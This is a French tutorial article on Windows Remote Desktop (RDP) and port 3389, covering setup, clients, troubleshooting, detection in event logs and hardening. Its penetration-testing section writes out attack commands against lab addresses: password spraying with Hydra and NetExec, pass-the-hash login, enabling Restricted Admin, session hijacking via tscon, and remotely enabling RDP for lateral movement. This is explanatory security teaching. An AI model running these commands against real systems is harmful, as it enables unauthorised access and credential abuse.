---
title: "RDP et port 3389 : fonctionnement, usage et attaques"
description: RDP est le Bureau à distance de Windows sur le port 3389. Activation, connexion depuis PC, Mac et Linux, tests de sécurité et protection, étape par étape.
image: /porta-3389-rdp.webp
draft: false
date: 2027-01-01
categories:
  - networking
subcategories:
  - porte
tags:
  - rdp
  - bluekeep
slug: rdp-port-3389
keyword: rdp
ai_label: translated
---
RDP (Remote Desktop Protocol) est le protocole qui vous permet d'utiliser un ordinateur Windows à distance, via le port 3389. Vous verrez ici comment l'activer, vous y connecter depuis n'importe quel système, comment on l'attaque lors d'un test d'intrusion et comment le sécuriser correctement.

## Que signifie RDP et à quoi sert-il ?

RDP signifie **Remote Desktop Protocol**, le protocole de Microsoft pour utiliser un ordinateur à distance. Vous voyez son écran, vous bougez la souris et vous ouvrez les programmes comme si vous étiez assis devant. Sous Windows, la fonction s'appelle **Bureau à distance**.

Les techniciens s'en servent pour gérer les serveurs, et ceux qui travaillent de chez eux pour entrer dans le PC du bureau. C'est justement pour cela qu'il intéresse aussi les attaquants : avec un mot de passe valide, ils obtiennent un bureau complet.

![Une connexion RDP passe par le port 3389](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDQxNiIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtWb3RyZSBQQyB8IFBDIGRpc3RhbnQmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgUmVxdcOqdGUgc3VyIGxlIHBvcnQgMzM4OSZxdW90OywgJnF1b3Q7MiAmZ3Q7IDEgfCBEZW1hbmRlIGxlIG5vbSBkJiN4Mjc7dXRpbGlzYXRldXIgZXQgbGUgbW90IGRlIHBhc3NlJnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IENsYXZpZXIgZXQgc291cmlzJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IEltYWdlIGRlIGwmI3gyNzvDqWNyYW4mcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iNDE2IiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjE0NiIgeTE9Ijc1IiB4Mj0iMTQ2IiB5Mj0iNDA0IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjQxNCIgeTE9Ijc1IiB4Mj0iNDE0IiB5Mj0iNDA0IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPHJlY3QgeD0iMTQzLjM4OCIgeT0iODkiIHdpZHRoPSIyNzMuMjI0IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTExIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4xLiBSZXF1w6p0ZSBzdXIgbGUgcG9ydCAzMzg5PC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIxMzgiIHgyPSI0MTAiIHkyPSIxMzgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjY4LjA4MTIiIHk9IjE2MiIgd2lkdGg9IjQyMy44MzgiIGhlaWdodD0iNTgiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIxODQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjIuIERlbWFuZGUgbGUgbm9tIGQndXRpbGlzYXRldXIgZXQgbGUgbW90IGRlPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iMjA3IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj5wYXNzZTwvdGV4dD4KICA8bGluZSB4MT0iNDE0IiB5MT0iMjM0IiB4Mj0iMTUwIiB5Mj0iMjM0IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxNzguNjM0IiB5PSIyNTgiIHdpZHRoPSIyMDIuNzMzIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMjgwIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4zLiBDbGF2aWVyIGV0IHNvdXJpczwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iMzA3IiB4Mj0iNDEwIiB5Mj0iMzA3IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxODAuMTc0IiB5PSIzMzEiIHdpZHRoPSIxOTkuNjUxIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMzUzIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj40LiBJbWFnZSBkZSBsJ8OpY3JhbjwvdGV4dD4KICA8bGluZSB4MT0iNDE0IiB5MT0iMzgwIiB4Mj0iMTUwIiB5Mj0iMzgwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyMCIgeT0iMjQiIHdpZHRoPSIyNTIiIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjE0NiIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+Vm90cmUgUEM8L3RleHQ+CiAgPHJlY3QgeD0iMjg4IiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iNDE0IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5QQyBkaXN0YW50PC90ZXh0Pgo8L3N2Zz4K)

## Port RDP : 3389 TCP et UDP

Le port par défaut de RDP est le **3389**. TCP suffit à lui seul pour ouvrir la connexion. UDP, s'il est disponible, rend l'image plus fluide.

Sur Internet, beaucoup le déplacent vers un autre numéro, par exemple la 33389 : cela réduit le bruit des bots, mais un scan le trouve quand même.

## Comment activer RDP sur Windows 11 et 10

Pour activer RDP, le PC auquel vous voulez vous connecter doit avoir **Windows Pro** ou une édition pour entreprises. Celui depuis lequel vous vous connectez peut avoir n'importe quelle édition, même Famille.

1. Ouvrez **Paramètres → Système → Bureau à distance**.
2. Activez l'option et cliquez sur **Confirmer**.
3. Notez le nom de l'ordinateur affiché sur la page.
4. Choisissez les utilisateurs autorisés à se connecter. Les administrateurs le peuvent déjà.

> N'ouvrez pas le port 3389 sur votre box pour atteindre le PC depuis l'extérieur. Utilisez d'abord un VPN, puis le Bureau à distance.

### RDP Wrapper sur Windows Famille : ça vaut le coup ?

**RDP Wrapper** est un programme non officiel qui tente d'activer le Bureau à distance sur les éditions Famille. Je ne vous le conseille pas : la dernière version publiée date de 2017, il peut cesser de fonctionner après une mise à jour de Windows et certains antivirus le suppriment. Mieux vaut passer à Windows Pro ou utiliser un autre logiciel de contrôle à distance.

## Connexion RDP depuis Windows, Mac et Linux

Pour une connexion RDP, choisissez le client RDP selon votre système :

| Depuis où vous vous connectez | Ce qu'il faut utiliser |
| --- | --- |
| Windows | **Connexion Bureau à distance**, déjà installée : cherchez `mstsc` |
| Mac, iPhone et iPad | **Windows App** de Microsoft |
| Android | **Remote Desktop** de Microsoft |
| Linux | FreeRDP ou Remmina |

Sous Windows, vous pouvez aussi l'ouvrir depuis le terminal. Si le port est différent, indiquez-le après les deux-points :

```bash
# Ordinateur Windows (Windows Pro requis)
mstsc /v:192.168.56.20
# Port différent de 3389
mstsc /v:192.168.56.20:3390
```

Sur Linux, avec FreeRDP :

```bash
# Kali et Ubuntu
sudo apt install freerdp2-x11
xfreerdp /v:192.168.56.20 /u:alice /p:'Spring2027!' /cert:tofu
```

`/cert:tofu` accepte le certificat la première fois et vous avertit si celui-ci change ensuite. Dans les guides, vous trouvez souvent `/cert:ignore` : il supprime tous les avertissements, donc utilisez-le uniquement en laboratoire.

### Logiciels gratuits pour RDP

| Logiciel | À quoi il sert |
| --- | --- |
| **Remote Desktop Connection Manager** | De Microsoft, pour Windows : organise de nombreux serveurs |
| **Remmina** | Sur Linux, ouvre RDP, VNC et SSH depuis une seule fenêtre |
| **Apache Guacamole** | Ouvre RDP dans le navigateur, en passant par un serveur à vous |
| **Chrome Remote Desktop** | Signé Google, il **n'utilise pas RDP** ni le port 3389. Pratique aussi depuis le téléphone et sur Windows Famille |

**Ctrl+Alt+Suppr** agit sur votre ordinateur, pas sur l'ordinateur distant. Depuis Windows, dans la session, appuyez sur **Ctrl+Alt+Fin**.

### RDP sur Ubuntu : se connecter à un PC Linux

L'inverse est aussi possible : vous pouvez vous connecter en RDP à un ordinateur Linux. Installez le serveur **xrdp** avec `sudo apt install xrdp` ; il faut un environnement graphique déjà présent. Ensuite, connectez-vous depuis Windows comme à un autre PC.

### Transférer des fichiers avec RDP

Le moyen le plus rapide est de copier-coller. Pour les gros fichiers, connectez un dossier de votre PC : dans la session, il apparaît comme un disque.

```bash
# Connecte le dossier local tools : dans la session, il apparaît comme un disque
xfreerdp /v:192.168.56.20 /u:alice /p:'Spring2027!' /drive:tools,/home/kali/tools +clipboard
```

Depuis Windows, vous trouvez la même chose dans **Afficher les options → Ressources locales → Plus → Lecteurs**. Faites-le uniquement avec des ordinateurs auxquels vous faites confiance : celui qui contrôle la machine distante peut lire le dossier que vous avez connecté.

## Changer le port RDP

Commencez par lire le numéro utilisé, depuis PowerShell en tant qu'administrateur :

```bash
Get-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp' -Name 'PortNumber'
```

Puis choisissez le nouveau et ouvrez-le dans le pare-feu :

```bash
$port = 3390
Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp' -Name 'PortNumber' -Value $port
New-NetFirewallRule -DisplayName 'RDP TCP 3390' -Direction Inbound -Protocol TCP -LocalPort $port -Action Allow
New-NetFirewallRule -DisplayName 'RDP UDP 3390' -Direction Inbound -Protocol UDP -LocalPort $port -Action Allow
```

Redémarrez le PC et connectez-vous en ajoutant le port. Changer de numéro **n'est pas une protection** : cela sert seulement à recevoir moins de tentatives automatiques.

## Fichier RDP : ce que c'est et quand il est dangereux

Un fichier `.rdp` contient les paramètres d'une connexion : adresse, utilisateur, écran, disques à partager. Un double-clic suffit pour vous connecter.

C'est aussi une ruse utilisée dans le phishing. Vous recevez par e-mail un fichier `.rdp`, vous l'ouvrez et votre PC se connecte au serveur de l'attaquant, **en partageant disques et presse-papiers**. Depuis avril 2026, Windows affiche un avertissement et laisse les partages désactivés : n'activez que ceux dont vous avez besoin.

Si vous distribuez vous-même les fichiers, signez-les. La première commande teste la signature, la seconde l'écrit dans le fichier :

```bash
rdpsign /sha256 CERTIFICATE_THUMBPRINT /l office.rdp
rdpsign /sha256 CERTIFICATE_THUMBPRINT office.rdp
```

La signature indique qui a créé le fichier. Elle ne dit pas que le serveur est sûr.

## RDP, VNC, RDS et VPN : les différences

| Nom | Ce que c'est | Quand c'est utile |
| --- | --- | --- |
| **RDP** | Le protocole de Microsoft pour utiliser un PC à distance | Travailler sous Windows |
| **RDS** | Les fonctions de Windows Server qui fournissent un bureau et des programmes à plusieurs personnes. Il utilise RDP | Entreprises avec beaucoup d'utilisateurs |
| VNC | Affiche l'écran de presque tous les systèmes | Assistance à quelqu'un qui est devant son PC |
| **VPN** | Relie votre PC à un réseau, pas à un écran | Rejoindre le réseau du bureau avant d'utiliser RDP |

## RDP ne fonctionne pas : que vérifier

Sur l'ordinateur distant, depuis une invite de commandes ouverte en tant qu'administrateur :

```bash
# 0 = Bureau à distance actif, 1 = désactivé
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections
# La ligne rdp-tcp doit être à l'écoute
qwinsta
# Quel processus utilise le port
netstat -ano | findstr ":3389"
```

| Problème | Cause probable | Que faire |
| --- | --- | --- |
| La connexion expire | Pare-feu, PC éteint ou adresse erronée | Vérifiez que le port répond depuis le même réseau |
| Erreur `0x204` depuis Mac ou téléphone | Le PC distant ne répond pas | Vérifiez que le Bureau à distance est actif et que le pare-feu le laisse passer |
| `fDenyTSConnections` repasse à 1 | Une stratégie de groupe le réécrit | Modifiez la stratégie, pas le registre |
| `rdp-tcp` n'écoute pas | Le service TermService est arrêté | Redémarrez-le |
| Mot de passe refusé | Utilisateur non autorisé ou mot de passe vide | Ajoutez-le aux utilisateurs du Bureau à distance |

## RDP dans un test d'intrusion : le port 3389

La première étape est de comprendre ce qu'il y a derrière le port et quelles méthodes d'accès il accepte :

```bash
nmap -Pn -sV -p 3389 --script rdp-enum-encryption,rdp-ntlm-info 192.168.56.20
```

```text
PORT     STATE SERVICE       VERSION
3389/tcp open  ms-wbt-server xrdp
| rdp-enum-encryption: 
|   Security layer
|     CredSSP (NLA): SUCCESS
|     CredSSP with Early User Auth: SUCCESS
|     Native RDP: SUCCESS
|     RDSTLS: SUCCESS
|     SSL: SUCCESS
|   RDP Encryption level: High
|     128-bit RC4: SUCCESS
|_  RDP Protocol Version:  RDP 5.x, 6.x, 7.x, or 8.x server
```

Il s'agit du résultat d'un de nos serveurs de test Linux. **NLA** (authentification avant le bureau) est présent, mais on trouve aussi **Native RDP**, l'ancienne méthode : ce serveur accepte les deux. Si vous ne voyez que CredSSP, NLA est obligatoire. Sous Windows, le script `rdp-ntlm-info` peut ajouter le nom de l'ordinateur, le domaine et la version, sans mot de passe.

### Tester les mots de passe sans se laisser piéger

En laboratoire, nous avons donné à Hydra trois mots de passe pour l'utilisateur `prova`. Seul le troisième était le bon.

```bash
hydra -t 1 -l prova -P passwords.txt rdp://192.168.56.20
```

```text
[WARNING] the rdp module is experimental. Please test, report - and if possible, fix.
[3389][rdp] host: 127.0.0.1   login: prova   password: sbagliata1
1 of 1 target successfully completed, 1 valid password found
```

Hydra a signalé comme valide `sbagliata1`, qui était **faux**. Son module RDP est expérimental et avec ce serveur il se trompe. Règle simple : un résultat ne vaut qu'après un vrai accès.

Dans un domaine Windows, il vaut mieux tester **un mot de passe sur beaucoup d'utilisateurs**, pour ne pas bloquer les comptes :

```bash
# Un seul mot de passe pour beaucoup d'utilisateurs
nxc rdp 192.168.56.0/24 -u users.txt -p 'Spring2027!' --continue-on-success
# Paires déjà connues : première ligne avec première ligne
nxc rdp 192.168.56.0/24 -u users.txt -p passwords.txt --no-bruteforce
```

Commencez par demander la règle de verrouillage des comptes : au bout de combien d'erreurs elle se déclenche et pour combien de temps. Quand vous trouvez des identifiants valides, NetExec peut enregistrer une capture d'écran comme preuve :

```bash
# Écran après la connexion
nxc rdp 192.168.56.20 -u alice -p 'Spring2027!' --screenshot --screentime 5
```

### Entrer avec le hash : Restricted Admin

En général, RDP demande le vrai mot de passe. Si le mode **Restricted Admin** est activé sur l'ordinateur, le hash NTLM d'un administrateur suffit. C'est un pass the hash qui donne accès au bureau :

```bash
xfreerdp /v:192.168.56.20 /u:administrator /pth:8846f7eaee8fb117ad06bdd830b7586c
```

Si le mode est désactivé et que vous avez déjà un autre accès administrateur, la valeur à modifier est celle-ci. Signalez ce changement dans le rapport et rétablissez la valeur à la fin :

```bash
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /d 0 /t REG_DWORD
```

### RDP hijacking : prendre la session d'un autre

Quiconque ferme la fenêtre sans se déconnecter laisse la session ouverte. Avec les droits **SYSTEM**, vous pouvez la reprendre **sans son mot de passe** :

```bash
# Qui est connecté et avec quel ID
query session
# Depuis SYSTEM : fait passer la session 2 dans la vôtre
tscon 2 /dest:rdp-tcp#5
```

Si cette liste contient un administrateur de domaine, vous avez trouvé un chemin vers tout le réseau. Ses identifiants peuvent encore être en mémoire, où les lit Mimikatz.

### Identifiants enregistrés et fichiers oubliés

Après un accès, regardez ce que l'utilisateur a enregistré :

```bash
# Identifiants enregistrés par l'utilisateur
cmdkey /list
# Fichiers de connexion dans les dossiers des utilisateurs
dir C:\Users\*.rdp /s /b
```

`cmdkey` affiche les noms des serveurs et des utilisateurs, pas les mots de passe. Il vous indique cependant où aller ensuite.

### BlueKeep : vérifier la CVE-2019-0708

**BlueKeep** permet d'exécuter du code sans mot de passe. Il touche Windows XP, Vista, 7, Server 2003, 2008 et 2008 R2 non mis à jour. Windows 8, Server 2012 et les versions suivantes n'en souffrent pas. Ce module se contente de vérifier :

```bash
msfconsole -q
use auxiliary/scanner/rdp/cve_2019_0708_bluekeep
set RHOSTS 192.168.56.20
run
```

Arrêtez-vous à la vérification. L'exploit peut bloquer le serveur avec un écran bleu : ne le lancez que si le client l'a demandé par écrit.

### Atteindre RDP à l'intérieur d'un réseau

Souvent le 3389 est fermé depuis l'extérieur et ouvert à l'intérieur. Si vous avez un accès [SSH](/fr/articles/ssh/) à une machine intermédiaire, créez un tunnel :

```bash
ssh -L 13389:10.10.20.5:3389 alice@192.168.56.10
xfreerdp /v:127.0.0.1:13389 /u:bob
```

De là part le mouvement latéral : on passe d'un ordinateur à l'autre avec des identifiants valides. Si vous avez un terminal administrateur mais que RDP est désactivé, ces commandes l'activent :

```bash
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall set rule group="@FirewallAPI.dll,-28752" new enable=Yes
```

C'est une modification très visible. Si un terminal vous suffit, WinRM fait moins de bruit.

### Touches rémanentes : la porte dérobée de l'écran de connexion

Quand on appuie cinq fois sur Maj, Windows ouvre `sethc.exe`. Celui qui est déjà administrateur peut lancer à sa place l'invite de commandes, avec les droits SYSTEM et avant la connexion. C'est une méthode connue pour **revenir plus tard**. Vérifiez si quelqu'un l'a fait :

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe"
```

Si une valeur `Debugger` apparaît, quelqu'un a détourné ce programme. Vérifiez aussi que `sethc.exe` est toujours le fichier signé par Microsoft.

## Repérer une attaque RDP dans les journaux

| Événement | Ce que cela signifie | Quand s'inquiéter |
| --- | --- | --- |
| **4624** type 10 | Connexion Bureau à distance réussie | Heure ou adresse inhabituelles |
| **4625** | Échec de connexion | Beaucoup d'erreurs en quelques minutes. Avec NLA, le type 3 peut apparaître |
| **4778** | Session reprise | Reconnexion sans nouvel accès |
| **4779** | Session déconnectée | Utile pour reconstituer la chronologie |

```bash
# Connexions RDP réussies : heure, utilisateur, adresse de celui qui entre
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4624} -MaxEvents 2000 |
  Where-Object { $_.Properties[8].Value -eq 10 } |
  Select-Object TimeCreated, @{n='User';e={$_.Properties[5].Value}}, @{n='IP';e={$_.Properties[18].Value}}
# Échecs de connexion comptés par adresse
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4625} -MaxEvents 2000 |
  Group-Object { $_.Properties[19].Value } | Sort-Object Count -Descending
```

Le signal le plus clair est la séquence : beaucoup de **4625** depuis la même adresse, puis un **4624** réussi. Le journal de Terminal Services conserve aussi les connexions et déconnexions :

```bash
Get-WinEvent -LogName 'Microsoft-Windows-TerminalServices-LocalSessionManager/Operational' -MaxEvents 20 |
  Select-Object TimeCreated, Id, Message
```

## Comment se défendre : sécuriser RDP

- **Jamais le 3389 sur Internet.** Passez par un VPN ou une passerelle Bureau à distance.
- **Second facteur** (MFA) pour chaque accès depuis l'extérieur.
- **NLA obligatoire**, pour que le bureau ne s'ouvre qu'après l'authentification.
- **Peu d'utilisateurs** dans le groupe Utilisateurs du Bureau à distance. Vérifiez-le chaque mois.
- **Verrouillage des comptes** après quelques erreurs, et mots de passe différents pour chaque administrateur local.
- **Sessions déconnectées fermées** automatiquement après un court délai : cela bloque le vol de session.
- **Pare-feu** : le port ne répond qu'aux adresses de ceux qui administrent.
- **Mises à jour** installées, et RDP désactivé là où il n'est pas nécessaire.

Ceux qui administrent des serveurs devraient se connecter avec **Remote Credential Guard** : `mstsc /remoteGuard`. Les identifiants restent sur votre PC, donc un serveur compromis ne peut pas les voler. Cela fonctionne avec Kerberos, c'est-à-dire dans un domaine.

## Questions fréquentes

**RDP est-il sûr ?** Oui, dans un réseau protégé et à jour, avec NLA et un second facteur. Exposé sur Internet avec un seul mot de passe, c'est l'une des cibles préférées.

**RDP est-il comme un VPN ?** Non. RDP vous permet d'utiliser un seul ordinateur, un VPN vous relie à un réseau. Souvent on les utilise ensemble.

**RDP utilise-t-il TCP ou UDP ?** Les deux, sur le port 3389. TCP est indispensable, UDP améliore la fluidité.

**Quelqu'un devant le PC voit-il ce que je fais ?** En général non : sur les versions de Windows à usage personnel, l'écran local se verrouille pendant que vous êtes connecté.

**Existe-t-il un RDP gratuit ?** Le Bureau à distance est inclus dans Windows Pro. Méfiez-vous des sites qui offrent du « free RDP » : ce sont des serveurs appartenant à d'autres, et ceux qui les gèrent peuvent voir mots de passe et fichiers.

## Sources

- [Microsoft : utiliser le Bureau à distance](https://support.microsoft.com/en-us/windows/how-to-use-remote-desktop-5fe128d5-8fb1-7a23-3b8a-41e636865e8c)
- [Microsoft : modifier le port du Bureau à distance](https://learn.microsoft.com/en-us/windows-server/remote/remote-desktop-services/clients/change-listening-port)
- [Microsoft : résoudre les problèmes du Bureau à distance](https://learn.microsoft.com/en-us/troubleshoot/windows-server/remote/rdp-error-general-troubleshooting)
